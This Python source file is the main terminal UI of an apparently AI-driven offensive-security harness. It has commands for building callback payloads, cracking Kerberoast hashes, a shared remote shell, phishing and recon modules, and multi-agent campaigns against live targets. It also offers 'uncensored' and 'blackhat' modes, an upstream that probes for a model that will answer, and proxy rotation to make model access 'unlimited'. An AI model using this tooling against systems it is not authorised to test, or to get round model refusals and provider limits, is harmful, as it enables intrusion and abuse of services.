"""The main Textual application."""

from __future__ import annotations

import asyncio
import dataclasses
import difflib
import functools
import inspect
import shutil
import textwrap
import threading
import time
from datetime import datetime
from pathlib import Path
from typing import TYPE_CHECKING, Callable

if TYPE_CHECKING:  # pragma: no cover - typing only, keeps the import graph flat
    from ..termcolors import TerminalColors

from rich.console import Group
from rich.table import Table
from rich.text import Text
from textual import on
from textual.app import App, ComposeResult
from textual.binding import Binding
from textual.containers import Horizontal, Vertical, VerticalScroll
from textual.events import Click, MouseMove, MouseUp, TextSelected
from textual.css.query import NoMatches
from textual.message import Message
from textual.screen import ModalScreen
from textual.widgets import Input, Static

from .. import ad as ad_mod
from .. import aihubmix as ah_mod
from .. import beatapi as bp_mod
from .. import browser as browser_mod
from .. import coarena as co_mod
from .. import connect as connect_mod

from .. import clip as clip_mod
from .. import crack as crack_mod
from .. import deepcode as deepcode_mod
from .. import discord_rpc as discord_mod
from .. import crownllm as cl_mod
from .. import kenari as kn_mod
from .. import dashpacket as dp_mod
from .. import sybil as sb_mod
from .. import antseed as as_mod
from .. import effort as effort_mod
from .. import gemini as gm_mod
from .. import hunt as hunt_mod
from .. import inferbase as ib_mod
from .. import inferx as ix_mod
from .. import infronai as inf_mod
from .. import iteracompute as ic_mod
from .. import ldxhub as ldx_mod
from .. import leadgen as leadgen_mod
from .. import mcp as mcp_mod
from .. import memory as memory_mod
from .. import moonmath as mm_mod
from .. import nousai as ns_mod
from .. import prismrouter as pt_mod
from .. import agentrouter as ar_mod
from .. import numes as nm_mod
from .. import nvidia as nv_mod
from .. import opencode as oc_mod
from .. import osint as osint_mod
from .. import openrouter as or_mod
from .. import osint_tree as osint_tree_mod
from .. import phish as phish_mod
from .. import payload as payload_mod
from .. import respan as rp_mod
from .. import reverse as reverse_mod
from .. import session as session_mod
from .. import sessions as sessions_mod
from .. import skills as skills_mod
from .. import shodan as shodan_mod
from .. import sources as sources_mod
from .. import team as team_mod
from .. import tokenharbour as th_mod
from .. import update as update_mod
from .. import tools as tools_mod
from .. import unrestricted as unr_mod
from .. import usage as usage_mod
from .. import voice as voice_mod
from .. import unorouter as uno_mod
from .. import wandb as wb_mod
from ..agent import Agent, Deliverable
from ..config import KNOWN_MODELS, MODES, Config, find_agents_file, price_for
from ..scope import Scope
from ..theme import (SYSTEM_THEME, THEME_HELP, THEME_NAMES, THINKING_VERBS,
                     agent_color, get_palette, is_custom, set_current_theme,
                     theme_choices)
from . import renderers as R
from .markdown import markdown_renderable
from .boot import BootScreen
from .complete import CompletionPopup, _iter_files
from .palette_cmd import CommandPalette, PaletteEntry
from .rails import LoopRail, SessionRail, TelemetryRail, TodoRail
from .web import WaveWeb
from .suiteui import SuiteScreen
from .widgets import (ChatPane, HeaderBar, ImagePane, PromptInput,
                      StatusBar, ZimPane)
from .rcepane import RCEPane
from .pentestpane import PentestPane


#: What `/zim-opencode` says while it works. Deliberately no counts: how many
#: proxies are in the pool says nothing about how many will be accepted (a pool
#: of 24 measured 12% usable at one point and 79% at another), so a number would
#: be noise dressed as information. The promise it does make — a working route,
#: and a different one next time — is one the command can actually keep.
_HUNTING = "ZIM IS MAKING IT UNLIMITED - FINDING THE BEST PROXIES ..."

#: Braille spinner. Chosen over the ASCII `|/-\` because it advances in place
#: without the baseline jitter that makes an ASCII spinner look like the line
#: is being rewritten.
_HUNT_FRAMES = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"

def session_work(*, exclusive: bool = False, thread: bool = False,
                 group: str = "") -> "Callable":
    """``@work``, but the worker runs in the session that spawned it.

    Textual's ``@work`` copies the *asyncio* context into the worker, which is
    not enough here: the session a piece of work belongs to is decided by the
    caller, and two turns started from two sessions must not share one. So the
    decorator wraps the method in a shim that sets ``sessions.CURRENT`` to the
    spawning session's uid before the body runs, and the body then reads
    ``self.agent`` / ``self.busy`` / ``self.cfg`` as that session.

    The group is suffixed with the session's uid for the same reason: Textual's
    ``exclusive=True`` cancels the previous worker *in the same group*, and
    without the suffix a turn in session 2 would cancel the turn in session 1.
    A caller that names its own group (``group="see"``) keeps it, suffixed the
    same way, so the two ``/see`` runs in two sessions do not cancel each other
    either.

    Thread workers get the same treatment. ``call_from_thread`` copies the
    context into the callback it posts, so a UI update from a thread worker
    lands in the right session too — measured, not assumed.
    """
    def decorator(method):
        @functools.wraps(method)
        def spawn(self, *args, **kwargs):
            session = self.book.current()
            uid = session.uid
            base = group or "default"
            name = f"{base}-s{uid}"

            if inspect.iscoroutinefunction(method):
                async def runner():
                    with sessions_mod.in_session(uid):
                        return await method(self, *args, **kwargs)
            else:
                def runner():
                    with sessions_mod.in_session(uid):
                        return method(self, *args, **kwargs)

            return self.run_worker(
                runner,
                name=method.__name__,
                group=name,
                description=f"{method.__name__} (session {uid})",
                exclusive=exclusive,
                thread=thread,
            )

        return spawn

    return decorator


def _dedupe(items) -> list[str]:
    """Order-preserving de-dupe.

    ``Scope.extract_targets`` can return the same host twice — its URL pass and
    its bare-token pass both match — and the operator should read the target
    once, not twice.
    """
    return list(dict.fromkeys(items))


def _ago(seconds: float | None) -> str:
    """A catalog's age in words — ``"just now"``, ``"4m old"``, ``"3h old"``.

    ``None`` means nothing has been fetched, which is not an age and must not
    render as one. `/model` uses this to say how current its list is instead of
    asserting that it is current; the whole point of the line is that the two
    cases — fetched a moment ago and fetched at startup — look identical
    otherwise.
    """
    if seconds is None:
        return "never fetched"
    if seconds < 45:
        return "just now"
    if seconds < 3600:
        return f"{int(seconds // 60)}m old"
    if seconds < 86400:
        return f"{int(seconds // 3600)}h old"
    return f"{int(seconds // 86400)}d old"


def _catalog_clause(age: float | None, ttl: float) -> str:
    """One honest clause about how current a fetched catalog is.

    ``age`` is ``None`` when nothing was ever fetched. At or past ``ttl`` the
    module's own readers have already handed back ``None`` in place of the
    list, so calling that "live" would contradict the very list above it.
    """
    if age is None:
        return "not fetched yet"
    if age >= ttl:
        return f"expired ({_ago(age)})"
    return f"live ({_ago(age)})"


#: `/crack`'s default budget. Thirty minutes, chosen so the ladder's *useful*
#: stages actually fit the case this command exists for. A Kerberoast hash —
#: what `/ad` produces — runs the dictionary in ~12s and best64 in ~16m on this
#: host, so a ten-minute default would drop best64, which is precisely the stage
#: that cracks corporate passwords. A default that excludes the stage that works
#: is not a default, it is a trap.
#:
#: The mask is still excluded (7h on a Kerberoast, 4m on an NTLM), and that is
#: correct: it is the escalation of last resort and the plan prints it as
#: dropped, by name. An operator who wants more or less says `--max-time`.
CRACK_DEFAULT_BUDGET = 1800.0


#: Column the model id is padded to in `/models`, before its blurb. Wide enough
#: for a TokenHarbour id with room to spare, and narrower than most OpenRouter
#: ids — which is the point of the over-long branch in `_show_models`: those wrap
#: rather than truncate, because the id is what the operator retypes.
_MODEL_COL = 34


def _upstream_style(palette, tier: str) -> str:
    """The colour for a UnoRouter upstream-redundancy tier.

    **This is ZimZilla's tier, not UnoRouter's status.** The gateway's catalog
    publishes a channel *list* and no per-channel health, so there is no green
    dot to read and none is invented: what is coloured here is how many channels
    stand behind a model, which is a fact, mapped through thresholds that are
    ours (see ``unorouter.UPSTREAM_THIN``). The count is printed next to the
    colour precisely so the colour can never be mistaken for a signal the
    gateway issued.

    ``unknown`` is deliberately dim rather than green or amber. A catalog that
    did not say is not a good sign or a bad one, and colouring it either way
    would be reading a fact into a blank.
    """
    return {
        "good": palette.accent,
        "thin": palette.amber,
        "single": palette.red,
        "unknown": palette.dim,
    }.get(tier, palette.dim)


def _parse_payload_args(args) -> tuple[dict, str]:
    """Parse `/payload`'s arguments. Returns ``(opts, err)``.

    Split out of the command so the parse is testable on its own, the same
    shape as ``_parse_crack_args``. Every malformed flag is refused here with
    the value named, rather than silently becoming part of the extension or a
    nonsense port — a wrong ``--lport`` produces a payload that calls back
    nowhere, and that failure is invisible until delivery.
    """
    opts: dict = {
        "ext": "",
        "lhost": None,
        "lport": payload_mod.DEFAULT_LPORT,
        "payload": None,
        "encoder": None,
        "iterations": None,
        "bad_chars": None,
        "template": None,
        "out": None,
        "dry_run": False,
        "handler_only": False,
    }

    valued = {
        "--lhost": "lhost", "--lport": "lport", "--payload": "payload",
        "--encoder": "encoder", "--iterations": "iterations",
        "--bad-chars": "bad_chars", "--template": "template", "--out": "out",
    }

    i = 0
    while i < len(args):
        arg = args[i]
        name = arg.partition("=")[0]
        if name in valued:
            value = arg.partition("=")[2] if "=" in arg else (
                args[i + 1] if i + 1 < len(args) else "")
            if "=" not in arg:
                i += 1  # consume the value too
            if not value:
                return opts, f"{name} needs a value"
            key = valued[name]
            if key == "lport":
                if not value.isdigit():
                    return opts, f"--lport takes a port number, not {value!r}"
                port = int(value)
                if not (1 <= port <= 65535):
                    return opts, f"--lport must be 1-65535, not {port}"
                opts["lport"] = port
            elif key == "iterations":
                if not value.isdigit():
                    return opts, f"--iterations takes a number, not {value!r}"
                opts["iterations"] = int(value)
            else:
                opts[key] = value
        elif arg in ("--dry-run", "-n"):
            opts["dry_run"] = True
        elif arg == "--handler":
            opts["handler_only"] = True
        elif arg.startswith("--"):
            return opts, (
                f"unknown flag {arg!r} — /payload takes <ext> "
                "[--lhost IP] [--lport N] [--payload ID] [--encoder E] "
                "[--iterations N] [--bad-chars B] [--template FILE] "
                "[--out PATH] [--dry-run] [--handler]")
        elif not opts["ext"]:
            opts["ext"] = arg
        else:
            return opts, (
                f"unexpected extra argument {arg!r} — /payload takes one "
                "extension")
        i += 1

    if not opts["ext"]:
        return opts, "usage: /payload <ext>  — /payload with no argument lists them"
    return opts, ""


def _parse_crack_args(args) -> tuple[str, int | None, float, bool, str]:
    """Parse `/crack`'s arguments. Returns ``(path, mode, max_time, deep, err)``.

    Split out of the command so the parse is testable on its own — every
    malformed flag is refused here, with the value named, rather than silently
    becoming part of the path or a nonsense budget. `--mode` is validated against
    the modes this command knows, because a wrong mode number does not fail: it
    spends the entire budget on a format that cannot match.
    """
    path_arg = ""
    mode: int | None = None
    max_time = CRACK_DEFAULT_BUDGET
    deep = False

    i = 0
    while i < len(args):
        arg = args[i]
        name = arg.partition("=")[0]
        if name in ("--mode", "--max-time"):
            value = arg.partition("=")[2] if "=" in arg else (
                args[i + 1] if i + 1 < len(args) else "")
            if "=" not in arg:
                i += 1  # consume the value too
            if not value:
                return "", None, max_time, deep, (
                    f"{name} needs a value, e.g. /crack hashes.txt "
                    f"{name} {'13100' if name == '--mode' else '600'}")
            if name == "--mode":
                if not value.isdigit():
                    return "", None, max_time, deep, (
                        f"--mode takes a hashcat mode number, not {value!r} — "
                        "try /crack --help for the ones this knows")
                mode = int(value)
                if mode not in crack_mod.HASH_MODES:
                    known = ", ".join(str(m) for m in sorted(crack_mod.HASH_MODES))
                    return "", None, max_time, deep, (
                        f"mode {mode} is not one /crack knows ({known}) — pass "
                        "--mode only for a format in that list, or let the file "
                        "be identified")
            else:
                try:
                    max_time = float(value)
                except ValueError:
                    return "", None, max_time, deep, (
                        f"--max-time takes seconds, not {value!r}")
                if max_time <= 0:
                    return "", None, max_time, deep, (
                        "--max-time must be greater than zero")
        elif arg == "--deep":
            deep = True
        elif arg.startswith("--"):
            return "", None, max_time, deep, (
                f"unknown flag {arg!r} — /crack takes "
                "<file|dir> [--mode N] [--max-time S] [--deep]")
        elif not path_arg:
            path_arg = arg
        else:
            return "", None, max_time, deep, (
                f"unexpected extra argument {arg!r} — /crack takes one path")
        i += 1

    return path_arg, mode, max_time, deep, ""


class PermissionModal(ModalScreen[str]):
    """Confirmation panel for gated tools. Dismisses with yes/no/always."""

    BINDINGS = [
        Binding("y", "choose('yes')", "yes"),
        Binding("n", "choose('no')", "no"),
        Binding("a", "choose('always')", "always"),
        Binding("escape", "choose('no')", "no"),
        Binding("enter", "choose('yes')", "yes"),
    ]

    def __init__(self, name: str, preview, palette, remaining: int = 0,
                 radius: str = "") -> None:
        super().__init__()
        self.tool_name = name
        self.preview = preview
        self.palette = palette
        self.remaining = remaining
        self.radius = radius

    def compose(self) -> ComposeResult:
        with Vertical(id="perm-box"):
            yield Static(id="perm-title")
            yield Static(id="perm-radius")
            with VerticalScroll(id="perm-body"):
                yield Static(id="perm-content")
            yield Static(id="perm-keys")
            yield Static(id="perm-progress")

    def on_mount(self) -> None:
        p = self.palette
        # Trap focus inside the modal so stray keys never reach the prompt.
        box = self.query_one("#perm-box")
        box.can_focus = True
        box.focus()
        title = Text()
        title.append("⚠ PERMISSION REQUIRED  ", style=f"bold black on {p.amber}")
        title.append("  " + self.preview.title, style=f"bold {p.primary}")
        self.query_one("#perm-title", Static).update(title)

        if self.preview.kind == "diff":
            verb = self.preview.title.split(" ", 1)[0]
            content = R.diff_panel(
                self.preview.title.split(" ", 1)[-1], self.preview.body, p, verb
            )
        else:
            content = R.render_output_text(self.preview.body, p)
        self.query_one("#perm-content", Static).update(content)

        # Blast radius: what this call would actually touch, before you answer.
        if self.radius:
            rad = Text()
            rad.append("⌖ ", style=p.dim)
            rad.append(self.radius, style=p.amber)
            self.query_one("#perm-radius", Static).update(rad)

        keys = Text()
        keys.append("[y]", style=f"bold {p.accent}")
        keys.append(" execute   ", style=p.dim)
        keys.append("[n]", style=f"bold {p.red}")
        keys.append(" deny      ", style=p.dim)
        keys.append("[a]", style=f"bold {p.primary}")
        keys.append(" always this session", style=p.dim)
        self.query_one("#perm-keys", Static).update(keys)

        if self.remaining:
            self.query_one("#perm-progress", Static).update(
                Text(f"  ({self.remaining} more tool call(s) queued this turn)", style=p.dim)
            )

    def action_choose(self, value: str) -> None:
        self.dismiss(value)


class ReconOverlay(ModalScreen[None]):
    """A centred window showing the recon phase working, live.

    Recon can run for minutes against a live target, and until it finishes the
    operator has nothing to look at — the zim-pane belongs to the waves, which
    have not started. So this floats over the middle of the screen and narrates
    what recon is actually doing: each tool call as it is made, and the model's
    prose as it is written.

    It is deliberately not a gate. There is nothing to confirm, so it takes no
    input, has no keys and cannot be dismissed by the operator — ``run_hunt``
    pops it when recon ends. ``can_focus = False`` keeps the prompt underneath
    alive, which is what lets ``/stop-hunt`` and the other busy-permitted
    commands still be typed while it is up.
    """

    can_focus = False

    def __init__(self, target: str, palette, cfg: Config) -> None:
        super().__init__()
        self.target = target
        self.palette = palette
        self.cfg = cfg
        #: The tail of the activity log. Bounded: a recon run makes dozens of
        #: calls, and the window only has room for the last few.
        self.lines: list[Text] = []
        self.calls = 0
        self.started = time.monotonic()

    def compose(self) -> ComposeResult:
        with Vertical(id="recon-box"):
            yield Static(id="recon-title")
            yield Static(id="recon-status")
            with VerticalScroll(id="recon-log"):
                yield Static(id="recon-lines")

    def on_mount(self) -> None:
        # A recon that finishes before this screen has mounted is not
        # hypothetical: a target that answers instantly runs recon to its
        # conclusion in the same tick it was pushed from, and `run_hunt` pops
        # the window as soon as recon is done. The pop tears the widget tree
        # down before the queued Mount message lands, so the children are
        # already gone by the time this runs — `query_one` then raises out of a
        # message handler, which Textual treats as an app crash. An overlay
        # that is on its way off screen has nothing to paint.
        p = self.palette
        t = Text()
        t.append("  ⟩ RECON  ", style=f"bold {p.bg} on {p.accent}")
        t.append("  mapping ", style=p.dim)
        t.append(self.target, style=f"bold {p.primary}")
        try:
            self.query_one("#recon-title", Static).update(t)
            self._paint_status()
        except NoMatches:
            return

    def note(self, event: dict) -> None:
        """Apply one recon event and repaint."""
        kind = event.get("type")
        p = self.palette
        if kind == "hunt_recon_tool":
            self.calls += 1
            tool = event.get("tool", "?")
            detail = tools_mod.summarise_call(tool, event.get("args") or {}, self.cfg)
            if len(detail) > 72:
                detail = detail[:71] + "…"
            t = Text()
            t.append(f"  {self.calls:>3}  ", style=p.dim)
            t.append("✗ " if event.get("blocked") else "▸ ", style=p.red if event.get("blocked") else p.accent)
            t.append(f"{tool:<12}", style=f"bold {p.primary}")
            t.append(detail, style=p.dim)
            self._push(t)
        elif kind == "hunt_recon_text":
            text = (event.get("text") or "").strip()
            if text:
                t = Text()
                t.append("       ", style=p.dim)
                t.append(text, style=p.primary)
                self._push(t)
        self._paint_status()

    def _push(self, line: Text) -> None:
        self.lines.append(line)
        if len(self.lines) > 200:
            self.lines = self.lines[-200:]
        try:
            self.query_one("#recon-lines", Static).update(
                Text("\n").join(self.lines[-40:])
            )
            self.query_one("#recon-log", VerticalScroll).scroll_end(animate=False)
        except NoMatches:
            # Torn down before it could mount — see on_mount. The lines are
            # still kept, so nothing is lost if it does come up.
            pass

    def _paint_status(self) -> None:
        p = self.palette
        elapsed = int(time.monotonic() - self.started)
        t = Text()
        t.append("  ", style=p.dim)
        t.append(f"{self.calls} call{'s' if self.calls != 1 else ''}", style=p.primary)
        t.append("   ·   ", style=p.dim)
        t.append(f"{elapsed // 60}:{elapsed % 60:02d}", style=p.primary)
        t.append("   ·   ", style=p.dim)
        t.append("working", style=f"bold {p.accent}")
        try:
            self.query_one("#recon-status", Static).update(t)
        except NoMatches:
            pass


class WaveOverlay(ModalScreen[None]):
    """The wave, drawn as panes around a tracker rail.

    Ten agents streaming into one transcript is unreadable — the operator sees
    interleaved tool output and has to reconstruct which agent is doing what,
    and the findings are buried in whichever stream happened to print them.
    This takes the screen for the duration of a wave and draws the shape
    instead: one pane per agent showing the command it is on and what that
    command returned, beside a rail that tallies what has been found,
    worst-first, as it is found.

    Like ``ReconOverlay`` it is a window you look at rather than answer, so
    ``can_focus = False`` — it never wants the keyboard for itself. Be clear
    about what that does and does not buy, because the difference matters when a
    campaign has to be stopped: it stops this screen from *taking* focus, but
    pushing any screen moves focus off the prompt and this one paints over it,
    so the prompt underneath is not reachable while it is up and ``/stop-hunt``
    cannot be typed from here. Two keys stand in for it: ``ctrl+x`` asks the
    campaign to stop the same way the command does, and ``ctrl+c`` interrupts
    harder — ``interrupt`` is a priority binding on the app, so it fires above
    the active screen and cancels the workers outright rather than letting the
    wave unwind. It is popped at the wave boundary and by the worker's
    ``finally``, so a stop or a crash mid-wave cannot strand it over a dead
    campaign.

    The drawing itself lives in ``ui/web.py``; this screen owns the timer that
    repaints it, the size it paints at, and the mouse and key handling. The
    repaint is on a timer rather than driven by events because three things on
    it change without any event: the elapsed clock, the flash that fades off an
    agent a couple of seconds after it reports, and the spinner that says a
    quiet agent is still working.
    """

    can_focus = False

    #: Repaint interval. Fast enough that the spinner and the flash read as
    #: live, slow enough that a full-canvas redraw is not competing with the
    #: agents' streaming for the UI thread.
    TICK = 0.25

    BINDINGS = [
        Binding("escape", "close_detail", "close", show=False),
        Binding("ctrl+x", "stop_hunt", "stop", show=False),
        Binding("left", "rail_narrower", "rail -", show=False),
        Binding("right", "rail_wider", "rail +", show=False),
        Binding("shift+left", "drawer_narrower", "drawer -", show=False),
        Binding("shift+right", "drawer_wider", "drawer +", show=False),
    ]

    class StopRequested(Message):
        """The operator asked to end the campaign from the wave view.

        A message rather than a direct call into the app, so this screen does
        not have to know how a hunt is stopped — it only has to know that the
        operator asked. The app owns ``_hunt_stop`` and decides what to do.
        """

    def __init__(self, target: str, palette, *, wave: int = 1,
                 size: int = 10) -> None:
        super().__init__()
        self.palette = palette
        self.web = WaveWeb(target, palette, wave=wave, size=size)

    def compose(self) -> ComposeResult:
        yield Static(id="wave-canvas")

    def on_mount(self) -> None:
        self._paint()
        self.set_interval(self.TICK, self._paint)

    # ---- events -----------------------------------------------------------
    def note(self, event: dict) -> None:
        """Apply one hunt event to the view. Repaint is left to the timer.

        Every event a wave produces that has something to draw is handled here.
        Three of them used to be routed to this screen by ``_hunt_run`` and then
        dropped on the floor — ``hunt_plan_text``, ``hunt_plan_tool`` and
        ``hunt_agent_result`` — which is why the panes showed a command and no
        output, and why the planner's turn was a blank screen.
        """
        etype = event.get("type")
        if etype == "hunt_plan":
            self.web.set_plan(event.get("workers") or [],
                              wave=event.get("wave", self.web.wave))
        elif etype == "hunt_agent_start":
            self.web.agent_start(event.get("name", ""), event.get("brief", ""))
        elif etype == "hunt_agent_tool":
            # The command, not the summary: the summary is clipped to 70 columns
            # for a transcript line, and the whole point of the pane is that it
            # has room for the real command.
            self.web.agent_activity(
                event.get("name", ""),
                tools_mod.summarise_call(event.get("tool", ""),
                                         event.get("args") or {},
                                         self.cfg_of(), max_len=400))
        elif etype == "hunt_agent_result":
            self.web.agent_result(
                event.get("name", ""),
                tools_mod.summarise_call(event.get("tool", ""),
                                         event.get("args") or {},
                                         self.cfg_of(), max_len=400),
                event.get("output", ""))
        elif etype == "hunt_agent_text":
            self.web.agent_text(event.get("name", ""), event.get("text", ""))
        elif etype == "hunt_agent_done":
            self.web.agent_done(event.get("name", ""), ok=bool(event.get("ok")))
        elif etype == "hunt_finding":
            self.web.add_finding(event.get("finding") or {})
            # Paint at once rather than waiting for the tick. A finding landing
            # is the one thing on this screen the operator is watching for, and
            # a quarter-second delay on it is the difference between the tracker
            # reading as live and reading as a poll.
            self._paint()
        elif etype == "hunt_plan_text":
            self.web.planner_text(event.get("text", ""))
        elif etype == "hunt_plan_tool":
            self.web.planner_tool(event.get("tool", ""),
                                  event.get("args") or {}, self.cfg_of())
        elif etype == "hunt_wave_end":
            self.web.end()

    def cfg_of(self):
        """The Config the summariser needs. Kept as a method so tests can stub it."""
        return self.app.cfg

    # ---- mouse ------------------------------------------------------------
    def on_click(self, event: Click) -> None:
        """A click resolves against the hit map the last render produced.

        The canvas fills this screen and sits at its origin, so the event's
        widget-relative coordinates are the grid coordinates — no translation,
        and no need for the view to predict where it drew anything.
        """
        hit = self.web.click(event.x, event.y)
        if hit is not None:
            self.web.hover = (event.x, event.y)
        self._paint()

    def on_mouse_move(self, event: MouseMove) -> None:
        """Track the pointer so clickable things can light up under it."""
        pos = (event.x, event.y)
        if pos != self.web.hover:
            self.web.hover = pos
            self._paint()

    def on_mouse_scroll_down(self, event) -> None:
        """Scroll the drawer, or rotate the pane window when it is closed."""
        self._scroll_detail(1)

    def on_mouse_scroll_up(self, event) -> None:
        self._scroll_detail(-1)

    def _scroll_detail(self, delta: int) -> None:
        if self.web.detail:
            self.web.scroll_detail(delta)
            self._paint()

    # ---- keys -------------------------------------------------------------
    def action_close_detail(self) -> None:
        if self.web.detail:
            self.web.close_detail()
            self._paint()

    def action_stop_hunt(self) -> None:
        """``ctrl+x`` — ask the app to end the campaign.

        This exists because this screen covers the prompt: ``/stop-hunt`` cannot
        be typed while the wave view is up (see the class docstring), so without
        a key here the only way out of a runaway campaign would be ``ctrl+c``,
        which cancels the workers outright rather than letting the wave unwind.

        Idempotent, and it paints immediately rather than waiting for the repaint
        timer so the footer confirms the keypress at once.
        """
        self.web.stopping = True
        self._paint()
        self.post_message(self.StopRequested())

    def action_rail_wider(self) -> None:
        self.web.resize_rail(2)
        self._paint()

    def action_rail_narrower(self) -> None:
        self.web.resize_rail(-2)
        self._paint()

    def action_drawer_wider(self) -> None:
        self.web.resize_drawer(4)
        self._paint()

    def action_drawer_narrower(self) -> None:
        self.web.resize_drawer(-4)
        self._paint()

    def _paint(self) -> None:
        try:
            canvas = self.query_one("#wave-canvas", Static)
        except NoMatches:
            # Torn down before it mounted, or already popped — see the note in
            # ReconOverlay.on_mount for how a wave can end in the tick it began.
            return
        size = self.size
        canvas.update(self.web.render(size.width, size.height))


class ScopePasteScreen(ModalScreen[str | None]):
    """A multi-line box for pasting a programme overview.

    The prompt is one row and would fold a pasted overview into a single line,
    so this takes the paste as a ``TextArea`` instead. ``ctrl+s`` submits the
    text and ``escape`` cancels; a cancel dismisses with ``None``.
    """

    DEFAULT_CSS = """
    ScopePasteScreen { align: center middle; background: $background 70%; }
    #scope-paste-box {
        width: 90%; height: 85%; border: round $secondary; padding: 1 2;
        background: $surface;
    }
    #scope-paste-hint { height: auto; margin-bottom: 1; }
    #scope-paste-text { height: 1fr; }
    """

    BINDINGS = [
        Binding("ctrl+s", "submit", "run", priority=True),
        Binding("escape", "cancel", "cancel", priority=True),
    ]

    def __init__(self, palette) -> None:
        super().__init__()
        self.palette = palette

    def compose(self) -> ComposeResult:
        from textual.widgets import TextArea
        with Vertical(id="scope-paste-box"):
            yield Static(
                "Paste the whole programme overview — scope, out of scope, rules.\n"
                "ctrl+s runs the validator · escape cancels",
                id="scope-paste-hint",
            )
            yield TextArea(id="scope-paste-text", soft_wrap=True, show_line_numbers=False)

    def on_mount(self) -> None:
        self.query_one("#scope-paste-text").focus()

    def action_submit(self) -> None:
        from textual.widgets import TextArea
        text = self.query_one("#scope-paste-text", TextArea).text
        self.dismiss(text if text.strip() else None)

    def action_cancel(self) -> None:
        self.dismiss(None)


class FindingsPanel(ModalScreen[None]):
    """The hunt's finding tracker, as its own window.

    The transcript shows a finding the moment it lands and then scrolls past it;
    the zim-pane shows only counts. Neither answers "what has this engagement
    actually found", which is the question the operator asks while it runs and
    again when it is over. So this floats a worst-first list over the screen:
    severity, title, asset, wave, and the evidence that proves it.

    It is a *view*, not a gate — ``can_focus = False`` so it never takes the
    keyboard, and ``escape`` (or ``/findings`` again) closes it. Note that this
    does *not* leave the prompt usable underneath: pushing a screen moves focus
    off the prompt and this one paints over it, so ``/stop-hunt`` cannot be typed
    while it is open and ``ctrl+c`` is the way to interrupt from here. (The same
    holds for ``WaveOverlay`` and ``ReconOverlay``; see ``WaveOverlay``'s
    docstring.) ``set_findings`` repaints it in place, so the hunt worker can push
    each new finding in without reopening the window.

    There is deliberately no click-to-dismiss: a click anywhere inside the
    panel bubbles to this screen, so handling clicks here would close the
    window the moment the operator clicked a finding to read it.
    """

    can_focus = False

    BINDINGS = [Binding("escape", "dismiss_panel", "close", show=False)]

    def __init__(self, palette, *, target: str = "", live: bool = False) -> None:
        super().__init__()
        self.palette = palette
        self.target = target
        #: Whether a campaign is still running, so the header can say LIVE vs a
        #: finished campaign read back off disk.
        self.live = live
        self.findings: list[dict] = []

    def compose(self) -> ComposeResult:
        with Vertical(id="findings-box"):
            yield Static(id="findings-title")
            with VerticalScroll(id="findings-log"):
                yield Static(id="findings-body")

    def on_mount(self) -> None:
        self._paint()

    def set_findings(self, findings: list[dict]) -> None:
        """Replace the list and repaint. Called as each finding lands."""
        self.findings = list(findings or [])
        self._paint()

    def action_dismiss_panel(self) -> None:
        self.dismiss(None)

    def _paint(self) -> None:
        try:
            self.query_one("#findings-title", Static).update(self._title())
            self.query_one("#findings-body", Static).update(self._body())
        except NoMatches:
            # Torn down before it mounted — the panel is dismissable and a hunt
            # can end in the same tick it was opened. Nothing to paint.
            return

    def _title(self) -> Text:
        p = self.palette
        t = Text()
        t.append("  ⟩ FINDINGS  ", style=f"bold {p.bg} on {p.accent}")
        t.append("  ", style=p.dim)
        t.append(self.target or "?", style=f"bold {p.primary}")
        t.append("   ", style=p.dim)
        t.append(f"{len(self.findings)}", style=f"bold {p.primary}")
        t.append(" found", style=p.dim)
        if self.live:
            t.append("   ·   ", style=p.dim)
            t.append("LIVE", style=f"bold {p.accent}")
        t.append("      ", style=p.dim)
        t.append("[esc] close", style=p.dim)
        return t

    def _body(self) -> Text:
        p = self.palette
        t = Text()
        if not self.findings:
            t.append("\n  nothing confirmed yet.\n\n", style=p.dim)
            t.append(
                "  A finding appears here the moment an agent reports one —\n"
                "  a title, the asset, and the evidence that proves it.\n",
                style=p.dim,
            )
            return t
        for i, f in enumerate(self.findings):
            if i:
                t.append("\n")
            t.append_text(R.finding_line(f, p))
            t.append("\n")
            t.append_text(R.finding_detail(f, p))
        return t


#: The `/help` reference, grouped. Each entry is
#: ``(key, label, blurb, [(command, description), ...])``.
#:
#: Grouped rather than one long list because the flat version had grown past
#: eighty rows: the operator had to read all of it to find one command, and
#: related commands (every upstream switch, every Shodan search) were scattered
#: in the order they happened to be added. The key is also what `/help <key>`
#: filters on, so a section has a name short enough to type.
HELP_GROUPS: list[tuple[str, str, str, list[tuple[str, str]]]] = [
    ("session", "SESSION", "start here · the session itself", [
        ("/help", "this reference"),
        ("/mode [name]", "switch mode: auto | edits | plan | zim | danger | uncensored | blackhat"),
        ("/clear", "wipe the transcript and conversation history"),
        ("/voice [on|off]", "spoken launch greeting and end-of-turn recap"),
        ("/discord-rpc [id|on|off|asset|logo]", "show ZimZilla on your Discord profile"),
        ("/scope", "show allow.yaml / out-of-scope.yaml status"),
        ("/exit", "leave the harness (Ctrl+D also works)"),
    ]),
    ("model", "MODEL & THINKING", "which model answers · and how hard it thinks", [
        ("/model [name]", "show or switch the model"),
        ("/effort [low|medium|high|off]", "raise or lower how hard the model thinks"),
        ("/think", "toggle showing the model's own reasoning"),
        ("/limits", "context window, round caps, timeouts, and their source"),
        ("/mcp [add|remove|connect|tools]", "connect MCP servers; their tools join the tool set"),
        ("/compact", "summarise history to free context"),
        ("/cost", "session token and cost breakdown"),
        ("/usage [reset]", "all-time usage — models, sources, tokens, daily graph"),
        ("/memory [add|forget|clear]", "what ZimZilla remembers about you"),
        ("/skills [on|off|inspect|reload]", "installed skills — pin one, disable one, read one"),
        ("/todos", "the model's todo list — what it is working on and what is done"),
        ("/rce [sessions]", "the shared remote shell — toggle the pane, or list sessions"),
        ("/update", "check the upstream and fast-forward onto new commits"),
    ]),
    ("upstreams", "UPSTREAMS", "where the tokens come from", [
        ("/zim-source", "show upstream sources and their status"),
        ("/zim-tokenharbour", "switch upstream to TokenHarbour (hosted)"),
        ("/zim-openrouter", "switch upstream to OpenRouter (hosted)"),
        ("/zim-unorouter", "switch upstream to UnoRouter (hosted, free models)"),
        ("/zim-unrestricted", "switch upstream to unrestricted.sh (hosted, uncensored, probes for a model that answers)"),
        ("/zim-respan", "switch upstream to Respan (hosted, free models only)"),
        ("/zim-numes", "switch upstream to Numes (hosted, free models only)"),
        ("/zim-crownllm", "switch upstream to CrowLLM (hosted, free models only)"),
        ("/zim-kenari", "switch upstream to Kenari (hosted, free models only)"),
        ("/zim-dashpacket", "switch upstream to Packet.ai Token Factory (direct, per-token)"),
